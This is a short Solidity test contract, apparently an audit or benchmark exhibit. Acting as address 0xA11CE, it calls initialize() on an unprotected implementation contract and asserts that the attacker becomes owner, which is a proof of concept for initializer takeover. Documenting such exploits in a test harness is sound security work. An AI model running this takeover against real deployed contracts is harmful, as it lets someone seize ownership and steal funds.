// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_230_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes memory data = abi.encodeWithSignature("initialize()");

        vm.prank(attacker);
        (bool ok,) = address(blueprint).call(data);

        assertTrue(ok, "initialize on implementation did not succeed");
        assertEq(blueprint.owner(), attacker, "attacker did not become owner");
    }
}
